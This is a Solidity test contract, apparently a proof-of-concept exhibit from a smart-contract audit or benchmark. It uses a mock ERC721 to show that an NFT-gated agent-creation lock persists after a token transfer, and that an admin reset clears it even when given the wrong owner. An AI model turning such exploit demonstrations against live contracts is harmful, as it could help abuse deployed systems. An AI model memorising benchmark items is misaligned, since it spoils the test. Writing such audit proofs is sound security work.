// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L04_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal alice = address(0xA11CE);
    address internal bob = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        // Alice uses token 123
        nft.mint(alice, 123);
        bytes32 p1 = bytes32(uint256(1));
        vm.prank(alice);
        blueprint.createAgentWithNFT(p1, "proposal", address(0), "url", 123);
        assertEq(uint256(blueprint.nftTokenIdMap(123)), 2, "token should be Pickup");

        // Simulate transfer to Bob
        nft.mint(bob, 123);

        // Bob is blocked while status remains Pickup
        bytes32 p2 = bytes32(uint256(2));
        vm.prank(bob);
        vm.expectRevert("NFT token id already used");
        blueprint.createAgentWithNFT(p2, "proposal", address(0), "url", 123);

        // Admin reset with Bob (exact current owner)
        blueprint.resetAgentCreationStatus(bob, 123);
        assertEq(uint256(blueprint.nftTokenIdMap(123)), 0, "reset should clear token status");

        // Bob can now create an agent: lock is not permanent
        bytes32 p3 = bytes32(uint256(3));
        vm.prank(bob);
        bytes32 req = blueprint.createAgentWithNFT(p3, "proposal", address(0), "url", 123);
        assertTrue(req != bytes32(0), "Bob should create agent after reset");
        assertEq(uint256(blueprint.nftTokenIdMap(123)), 2, "token should be Pickup again");

        // Probe: reset with wrong address (Alice) still clears token status
        nft.mint(alice, 456);
        bytes32 p4 = bytes32(uint256(4));
        vm.prank(alice);
        blueprint.createAgentWithNFT(p4, "proposal", address(0), "url", 456);
        nft.mint(bob, 456);
        blueprint.resetAgentCreationStatus(alice, 456); // wrong current owner
        assertEq(uint256(blueprint.nftTokenIdMap(456)), 0, "reset does not require exact owner");
        bytes32 p5 = bytes32(uint256(5));
        vm.prank(bob);
        bytes32 req2 = blueprint.createAgentWithNFT(p5, "proposal", address(0), "url", 456);
        assertTrue(req2 != bytes32(0), "Bob should create with token 456 after wrong-owner reset");
    }
}
